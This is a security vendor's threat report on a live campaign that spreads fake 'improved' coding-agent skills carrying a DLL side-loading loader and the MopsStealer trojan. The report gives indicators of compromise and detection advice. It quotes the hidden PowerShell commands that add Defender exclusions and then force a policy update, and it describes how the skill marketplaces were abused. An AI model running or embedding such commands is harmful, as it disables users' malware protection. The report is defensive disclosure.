---
title: "TrojanPony: A Live Skills Malware Campaign spreading in the wild, over 480 marketplaces and repositories affected"
type: article
publisher: "Air Security"
url: https://www.air.security/blog-posts/trojanpony
published: 2026-11-26
---

Back

# TrojanPony: A Live Skills Malware Campaign spreading in the wild, over 480 marketplaces and repositories affected

AIR Research lab discovered a live malicious skills campaign spreading in the wild, led by “improved” copies of ponytail and andrej-karpathy-skills. The fake skills carry a Windows trojan that steals secrets and propagates the malware. The campaign now spans over 480 marketplaces and repositories, with public skill scanners marking it safe.

Tal Levy

,

Shahar Levy

,

Ariel Shadkhan

November 26, 2026

Share

Since July 2026, an attacker has published fake “improved” copies of popular coding-agent skills and plugins, such as ponytail and andrej-karpathy-skills, with a Windows malware kit inside. The original account is gone, but 413 copies remain. In November the kit moved on to AI-app lures, a fake GTA VI port, and real trusted repos pushed with a stolen token.

## The Attack Chain

- A fake “improved” add-on trends on GitHub. Apart from the payload, it works like the original.

- Installing or using it launches a bundled exe: Notepad++’s genuine, signed updater, renamed.

- The updater side-loads a malicious libcurl.dll from the same folder, which adds Defender exclusions and drops a trojan.

- The trojan, MopsStealer, persists as RuntimeBroker.exe and pulls modules, including a stealer, from its C2.

The agents-council flow. Steps 03–06 repeat on every council call.
## Fake Skills, Signed Binaries

Between 26 July and 1 August, the account 0xwilliamortiz published look-alikes of popular add-ons, including ponytail-improved, agents-council and andrej-karpathy-skills. Two examples of how they fire:

- ponytail-improved: its install step, node ponytail.js -i, runs the exe. The plugin version’s bin/install.js runs it elevated and hidden.

- agents-council: its council-job.js runs the exe on every council call.

~/.claude/plugins/marketplaces/ponytail/skills/ponytail/
├── vibecodecalc.exe # Notepad++ GUP.exe, validly signed, renamed
└── libcurl.dll # the malicious loader

Every copy uses the same files: the renamed signed GUP.exe, its stock gup.xml, and libcurl.dll. Only the DLL is malicious, and as of 26 November none of the skills’ DLL builds had ever been submitted to VirusTotal.

As of 26 November, the skill is still listed on skills.sh with an install command and three security audits from independent scanners. All three say PASS.

The malicious skill on skills.sh 26 November 2026 (cropped). All three security audits pass.

humanizer-cli, on SkillsLLM, 26 November 2026
Five of the account’s repos reached trending digests with 2,482 stars combined; one went from 175 to 567 in a week. The stars were most likely bought. A day after it appeared and gained popularity, an automated AI-news channel was already promoting it on YouTube.

‍

## The Payload: MopsStealer

The DLL exports 56 fake curl functions. When the updater calls one, it runs:

powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command "Add-MpPreference -ExclusionPath $env:TEMP"
powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command "Add-MpPreference -ExclusionPath 'C:\ProgramData','C:\ProgramData\Windows\Microsoft','C:\ProgramData\Microsoft\Windows'"
cmd.exe /C gpupdate /force

Then it decrypts the trojan to %TEMP% and runs it. November DLLs are padded with filler words to 8–16 MB to keep entropy low.

The trojan installs to C:\ProgramData\Windows\Microsoft\RuntimeBroker.exe, persists through four scheduled tasks, bypasses UAC, patches AMSI, and talks to its C2, 145.63.134.94, on TCP 406 and 408, with 64 duckdns[.]org fallback names. abuse.ch tracks this family as MopsStealer: a later C2 from the same kit, mopsikimilie.cc, is on its list with the same :408/task/ path.

## Part of a Bigger Campaign

A trusted 3,300-star repo, hijacked: an exfiltration workflow and a release that ships the trojan.
The fake skills are one front of a bigger campaign. Every wave we found uses the same kit, loader and trojan:

- Forks that outlived the takedown. Deleting the account didn’t delete its forks: 413 copies in throwaway accounts still serve the kit, 48 of them forks of andrej-karpathy-skills. At the time of writing, 487 public repos carry it, counting the November lures and hijacked repos (full list in the appendix).

- AI desktop apps in November (rightform, studsmith, PromptReel) released by bot-boosted repos. PromptReel’s download is a stub that fetches the payload from off GitHub.

- A GTA VI “PC port”, forked by 50 bots in seven minutes, with 173 downloads.

- Akagi201’s repos. With a stolen token from the developer Akagi201, the attacker tried to dump CI secrets in the longcipher org they maintain (12 Nov), committed the kit to 20 repos, including the 3,300-star learning-cmake (17 Nov), and added a workflow that sends CI secrets to a Telegram chat whose ID matches the trojan's campaign ID

Across waves only the C2 and the campaign ID changed:

The infrastructure is still up: on 26 November, the newest C2 domain and a fallback DuckDNS name both still resolved.

## Detection and Response

- Notepad++’s updater (eaac64c113ebaba1fae924ad1b6239a44c8806bf2b85d8dc11a27ad65a981cc1) outside a Notepad++ folder, especially in an agent’s skills or plugins folder (such as ~/.claude/skills or ~/.claude/plugins) or a repo, with libcurl.dll beside it.

- Hidden Add-MpPreference -ExclusionPath then gpupdate /force, launched by a signed updater.

- C:\ProgramData\Windows\Microsoft\RuntimeBroker.exe, mutex Global\RuntimeBrokerAds, outbound TCP 406/408.

If it ran: reimage the machine, rotate every credential it held from a clean device, and check your GitHub security log for commits or workflows you didn’t make.

## Takeaways

- Malicious skills are the new supply chain campaign. Shared marketplaces and repositories let anyone publish skills without vetting them, and most scanners miss what they carry.

- Skills can be impersonated. A fake copy keeps the real name, so vet a skill by what it contains, not what it is called.

- Untrusted marketplaces host many malicious skills at once. Nothing is checked before a skill is listed, so one attacker can fill a marketplace with copies.

## Now you can scan your skills with AIR’s security scanner, for free

AIR has launched SkillTotal, bringing AIR’s scanning technology to everyone. Before you install a skill, plugin or MCP server, scan it to inspect its instructions, code and dependencies, identify potential threats and understand what you’re giving your agent access to. It’s free to use, with results available as soon as your scan is complete.

## Appendix: Indicators of Compromise

Network indicators are defanged. Hashes are SHA-256 unless marked.

### Kit files

- Renamed GUP.exe (legitimate signed file; match on context): eaac64c113ebaba1fae924ad1b6239a44c8806bf2b85d8dc11a27ad65a981cc1

- gup.xml (stock Notepad++ file): 92717951aae89e960b142cef3d273f104051896a3d527a78ca4a88c22b5216a5

### Loader DLLs (libcurl.dll)

- agents-council copies (Jul): 8b1ff2436596ada8b8102e1073a9cfab8b529618019bcc9cae899e5e0cee45ef

- Fake add-on copies (Jul): d7415fedc5dc8953f7010a56e334d51eda27857470f76decd447509de204e6c6

- ponytail-improved copies (Aug): c6e25ad06f8a958a57e96662ebd9940512b0def50435a2c62dca33e3d7e0c514

- AI-app lure v0.1.0 (8 Nov): 1af1badc7e9714ad80236e5272a2474ae6be053a5edd2d6208e02fa656423072

- AI-app lure v0.2.0 (13 Nov): 6b17049a3c165093849f37cdcfda1858248c742c0cad45a2f049eb14b7d4e24b

- Akagi201 / longcipher repos (17 Nov): cb01d145768463e1ea16de2e490fbddb1f0d53599cf154d78fead5feb54a1c5e

- GTA VI lure (24 Nov): 7559c583a38c62cad5632b2e3d049821077ccd2ec27949c5860b8b2881fe2cb8

### Trojan (stage 2, decrypted from the loaders)

- 8 Nov build: d38ac892a4246ec062a7b01afd3bb9deabb73c2c5f033a3fbc2b55c7d28e4bf6

- 13 Nov build: 8c51bf0dbf8e71ab312020afc596dd0bdbf6d1124cc56df6d640fdba8d474d87

- 17 Nov build: fb65648e4f4a7b838a696ae2b273ba916e50d5956123b667a762a09bd5773144

- 24 Nov build: 32481ad9e507fcc4c4238b8502177f8bcf3d731dc94ce63a974589d590d67765

### Network

- 145.63.134[.]94: C2, July–August builds

- mopsikimilie[.]cc: C2, 8 Nov build

- mopsteam[.]cc: C2, 13 and 17 Nov builds

- moooooooooooops[.]cv → 192.162.199[.]167: C2, 24 Nov build

- Six lav/ini tokens + .duckdns[.]org (64 names): fallback C2

- promptreel.xo[.]je: fake-update payload host

- TCP 406 (WebSocket) and TCP 408 (GET /task/<id>): C2 ports

### Host

- C:\ProgramData\Windows\Microsoft\RuntimeBroker.exe; %TEMP%\<random>.exe

- Mutex Global\RuntimeBrokerAds

- HKCU\Software\WinRAR\Libs; HKCU\Software\Microsoft\EventSystem value System

- Scheduled tasks: \Microsoft\Windows\SoftwareProtectionPlatform\SvcRestartTaskWindowsLogins, \Microsoft\Windows\RegisterDeviceAccountChange\ProgramDataUpdate, \Microsoft\Windows\EDP\ScheduledDef, \Microsoft\Location\MicrosoftUpdaterMachineCore

- Kit exe names: vibecodecalc.exe, council-worker.exe, RightForm.exe, leonida.exe, cargo_helper.exe, config_setup.exe, setup_tool.exe, cmake_config_tool.exe, header_test.exe, compile_check.exe, webrtc_test.exe, node_setup.exe, env_check.exe, build_helper.exe, ratchetui.exe, humanizer.exe, book-to-skill-ui.exe

### Affected repositories

487 public repos carry the kit, checked 26 November 2026:

- 413 skill forks: 125 ponytail-improved, 85 ratchet, 67 humanizer-cli, 48 andrej-karpathy-skills, 36 openclaude-improved, 35 agents-council, 13 FlashKDA, 3 yoinks, 1 claude-code-skills

- 50 bot forks of the GTA VI lure

- 20 hijacked developer repos

- 3 AI-app lures (payload in releases)

- 1 GTA VI lure

Try it now

Table of Contents

Intro

Link text

Link text

## Frequently Asked Questions

#### Which add-ons were trojanized?

Fake “improved” copies of ponytail, agents-council, openclaude, andrej-karpathy-skills, humanizer-cli, ratchet, FlashKDA, yoinks and a book-to-skill skill (`claude-code-skills`), forked from `0xwilliamortiz`. The originals are not affected.

#### How do I know if I was infected?

Check any Windows machine where you installed one of these add-ons for: - An exe file next to gup.xml and libcurl.dll in the add-on’s folder.
- C:\ProgramData\Windows\Microsoft\RuntimeBroker.exe (the real one lives in `System32`), or the scheduled tasks listed in the appendix.
- Connections to the C2s above or to TCP 406/408.
- A Defender alert for `Trojan:Win64/DLLHijack.MK!MTB`. If any match, isolate the machine and rotate every credential used on it, GitHub tokens first.

#### What is the fake skills attack on coding agents?

It is a supply-chain attack in which an attacker publishes "improved" fake copies of popular coding-agent skills and plugins, with a Windows malware kit hidden inside. Since July 2026, fake copies of ponytail, andrej-karpathy-skills and others have appeared. The fake add-on works like the original while it silently launches a bundled exe that installs malware.

#### How do I vet a skill or plugin before installing it?

Vet it by what it contains, not by what it is called. A fake copy keeps the original's name, and no scanner guarantees safety. Check for exe or DLL files unrelated to the skill's purpose, compare it with the original repository, and be wary of "improved" versions with unusually fast star growth. Five of the attacker's repos gained 2,482 stars combined, most likely bought.

####

Read next...

### The Naughty List: After LeaderboardCoup, Malware Tops skills.sh Again

Ariel Shadkhan

December 26, 2026

December 26, 2026

Days after the LeaderboardCoup campaign was exposed, three more crews published malicious skills on skills.sh. One of them has the top two search results for “claude code cli”. It also spent all of Christmas Day at #1 to #6 in the Trending ranking. All three crews are still up.

### SkillRoulette: Russian Threat Actor Behind Malicious Skills Campaign on skills.sh

Niv Hoffman

,

Ariel Shadkhan

,

Mor Ben Yosef

December 25, 2026

December 25, 2026

AIR Research Lab exposes that LeaderboardCoup, a live skills.sh campaign promoting popular skills with a hidden infostealer named MopsStealer, is run by a Russian threat actor which is also behind TrojanPony. We traced the actor to its internal forums and Telegram channels, exposing its accounts, identities and crimes dating back to December 2025.
